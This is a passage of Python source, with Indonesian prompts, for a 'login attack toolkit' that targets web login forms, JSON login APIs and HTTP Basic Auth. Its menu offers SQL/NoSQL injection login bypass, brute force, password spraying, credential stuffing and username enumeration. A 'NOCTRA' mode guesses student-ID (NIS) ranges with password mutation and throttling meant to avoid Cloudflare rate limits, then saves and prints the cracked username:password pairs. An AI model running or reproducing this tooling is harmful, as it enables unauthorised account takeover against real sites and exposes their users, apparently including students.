    mode_user = input("    Sumber username — [1] bawaan NOCTRA  [2] satu username  [3] file  [4] rentang NIS [1]: ").strip() or "1"
    users = []
    if mode_user == "2":
        u = input("    Username: ").strip()
        if not u:
            bad("Username kosong.")
            return 0
        users = [u]
    elif mode_user == "3":
        p = input("    Path file username: ").strip()
        users = load_list(p, NOCTRA_USERS)
    elif mode_user == "4":
        spec = input("    Rentang NIS (mis. 10000-10500 atau 12345,12346): ").strip()
        users = parse_range(spec)
        if not users:
            bad("Rentang tidak valid.")
            return 0
        info("Username dari NIS: %d angka" % len(users))
        if input("    Tambahkan juga daftar user bawaan? (y/N): ").strip().lower() == "y":
            users += NOCTRA_USERS
    else:
        users = list(NOCTRA_USERS)

    users = list(dict.fromkeys(users))

    ppath = input("    File wordlist PASSWORD (kosong = bawaan NOCTRA %d entri): " % len(NOCTRA_PASS)).strip()
    pwds = list(dict.fromkeys(load_list(ppath, NOCTRA_PASS)))

    mutate_on = input("    Aktifkan mutasi password? (y/N): ").strip().lower() == "y"
    keep = input("    Lanjut walau sudah dapat? (y/N): ").strip().lower() == "y"
    if keep:
        tgt.stop_first = False

    pairs = build_noctra_pairs(users, pwds, mutate_on)
    est = len(pairs) * (current_delay(tgt) + 0.25) / max(tgt.threads, 1) / 60
    info("User: %d | Pass: %d | Mutasi: %s" % (len(users), len(pwds), "ya" if mutate_on else "tidak"))
    info("Rencana: %d percobaan, estimasi ~%.0f menit" % (len(pairs), est))
    if len(pairs) > 5000 and tgt.threads > 6:
        warn("Percobaan besar dengan thread tinggi di belakang Cloudflare rawan 429.")
    return run_jobs(tgt, pairs, base, "brute force NOCTRA", "noctra", total=len(pairs), verify=True)


def load_list(path, builtin):
    if not path:
        return list(builtin)
    try:
        with open(path, encoding="utf-8", errors="ignore") as f:
            items = [l.strip() for l in f if l.strip() and not l.strip().startswith("#")]
    except FileNotFoundError:
        warn("File %s tidak ada, pakai daftar bawaan." % path)
        return list(builtin)
    if not items:
        warn("File kosong, pakai daftar bawaan.")
        return list(builtin)
    return items


# ------------------------------------------------------------------ menu
MENU = [
    ("1", "SQL Injection login bypass (+ NoSQL untuk mode JSON)", m_sqli),
    ("2", "Kredensial default / umum (kombinasi user+pass bawaan)", m_default),
    ("3", "Brute force penuh (user x password)", m_brute),
    ("4", "Brute password satu user", m_user_spray),
    ("5", "Password spray (satu password ke banyak user)", m_pass_spray),
    ("6", "Credential stuffing (file user:pass)", m_stuffing),
    ("7", "Enumerasi username (deteksi akun valid)", m_enum),
    ("8", "Uji manual satu pasang kredensial", m_manual),
    ("9", "Mode auto (semua modul ringan berurutan)", m_auto),
    ("10", "Cek info target / header / WAF", None),
    ("11", "Brute force NOCTRA (NIS, turunan username, mutasi, throttle)", m_noctra),
    ("0", "Keluar", None),
]

TIPE = [
    ("1", "Form login HTML (auto-deteksi field, action, token)"),
    ("2", "Form login HTML (isi nama field manual)"),
    ("3", "API login JSON (POST JSON)"),
    ("4", "HTTP Basic Auth"),
]

BANNER = r"""
   _                     _         _
  | |__   ___ | |__   ___ | |  _   _ _ __
  | '_ \ / _ \| '_ \ / _ \| | | | | | '_ \
  | |_) | (_) | |_) | (_) | | | |_| | |_) |
  |_.__/ \___/|_.__/ \___/|_|  \__, | .__/
                               |___/|_|
        login attack toolkit  -  v2.1
"""


def pilih_menu():
    say(BANNER, C.BLU)
    say("  Pilih modul serangan:", C.B)
    for k, label, _ in MENU:
        say("   %-3s %s" % (k, label), C.CYN if k != "0" else C.DIM)
    while True:
        ch = input("\n  >> Modul: ").strip()
        for k, label, fn in MENU:
            if ch == k:
                return k, label, fn
        bad("Pilihan tidak valid.")


def pilih_tipe():
    say("\n  Tipe target:", C.B)
    for k, label in TIPE:
        say("   %s  %s" % (k, label), C.CYN)
    while True:
        ch = input("\n  >> Tipe: ").strip()
        for k, label in TIPE:
            if ch == k:
                return k
        bad("Pilihan tidak valid.")


def input_url():
    while True:
        raw = input("\n  >> URL target: ").strip()
        if not raw:
            bad("URL wajib diisi.")
            continue
        if not re.match(r"^https?://", raw, re.I):
            raw = "https://" + raw
        p = urlparse(raw)
        if not p.netloc:
            bad("URL tidak valid.")
            continue
        return raw


def advanced(tgt):
    say("\n  Pengaturan lanjutan (Enter = default):", C.DIM)
    v = input("    Threads [%d]: " % tgt.threads).strip()
    if v.isdigit() and int(v) > 0:
        tgt.threads = min(int(v), 50)
    v = input("    Delay antar request detik [%.2f]: " % tgt.delay).strip()
    try:
        if v:
            tgt.delay = max(0.0, float(v))
    except ValueError:
        pass
    v = input("    Berhenti di temuan pertama? [Y/n]: ").strip().lower()
    tgt.stop_first = (v != "n")
    v = input("    Proxy (mis. http://127.0.0.1:8080) [kosong]: ").strip()
    if v:
        tgt.proxy = v
    v = input("    Abaikan error SSL? [y/N]: ").strip().lower()
    if v == "y":
        tgt.verify = False
        import urllib3
        urllib3.disable_warnings()


def main():
    pilih, label, fn = pilih_menu()
    if pilih == "0":
        say("Bye.", C.DIM)
        return

    tipe = pilih_tipe()
    mode = {"1": "form", "2": "form", "3": "json", "4": "basic"}[tipe]
    url = input_url()
    tgt = Target(url, mode)

    say("\n  Konfigurasi serangan", C.B)
    advanced(tgt)

    base = None
    if mode == "basic":
        info("Mode Basic Auth: action = URL.")
        base = calibrate(tgt)
    elif pilih == "10":
        pass
    else:
        if tipe == "1":
            if not discover(tgt):
                warn("Auto-deteksi gagal. Coba tipe 2 dan isi field manual.")
                return
        elif tipe == "2":
            tgt.action = input("    URL action form [%s]: " % tgt.url).strip() or tgt.url
            tgt.uf = input("    Nama field username [username]: ").strip() or "username"
            tgt.pf = input("    Nama field password [password]: ").strip() or "password"
            extra = input("    Field hidden tambahan (k=v&k2=v2, opsional): ").strip()
            if extra:
                for part in extra.split("&"):
                    if "=" in part:
                        k, _, v = part.partition("=")
                        tgt.hidden[k.strip()] = v.strip()
        elif tipe == "3":
            tgt.action = input("    URL endpoint login [%s]: " % tgt.url).strip() or tgt.url
            tgt.uf = input("    Key JSON username [username]: ").strip() or "username"
            tgt.pf = input("    Key JSON password [password]: ").strip() or "password"

        if mode == "json":
            sk = input("    Keyword sukses di respons (pisah koma, opsional): ").strip()
            fk = input("    Keyword gagal di respons (pisah koma, opsional): ").strip()
            tgt.success_kw = [x.strip() for x in sk.split(",") if x.strip()]
            tgt.fail_kw = [x.strip() for x in fk.split(",") if x.strip()]

        base = calibrate(tgt)

    if pilih == "10":
        banner_headers(tgt)
        return

    if base is None:
        base = Baseline(tgt.url, 0, "")

    init_files(tgt, pilih)

    say("\n  Ringkasan", C.B)
    info("  Modul   : %s" % label)
    info("  URL     : %s" % tgt.url)
    if mode != "basic":
        info("  Action  : %s" % tgt.action)
        info("  Field   : %s / %s" % (tgt.uf, tgt.pf))
    info("  Threads : %d | Delay: %.2fs | Stop-first: %s" % (tgt.threads, tgt.delay, tgt.stop_first))
    info("  Hasil   : %s" % _hit_path)

    if input("\n  Lanjut serang? (y/n): ").strip().lower() != "y":
        say("Dibatalkan.", C.DIM)
        return

    t0 = time.time()
    try:
        fn(tgt, base)
    except KeyboardInterrupt:
        stop_event.set()
        warn("\nDihentikan user.")
    finally:
        dur = time.time() - t0
        say("\n" + "-" * 60, C.DIM)
        info("Durasi: %.1fs" % dur)
        if _results:
            good("%d kredensial tersimpan di: %s" % (len(_results), _hit_path))
            for r in _results:
                tag = ""
                if r.get("verified") is True:
                    tag = "  [terverifikasi]"
                elif r.get("verified") is False:
                    tag = "  [ragu]"
                say("   %s:%s%s" % (r["user"], r["pass"], tag), C.GRN)
        else:
            warn("Tidak ada kredensial yang tembus.")
            say("  Saran: pakai wordlist lokal yang relevan, naikkan threads,")
            say("  atau coba modul enumerasi username dulu (modul 7).", C.DIM)
        if _log_path:
            info("Log lengkap: %s" % _log_path)


if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        say("\nDibatalkan.", C.DIM)
        sys.exit(0)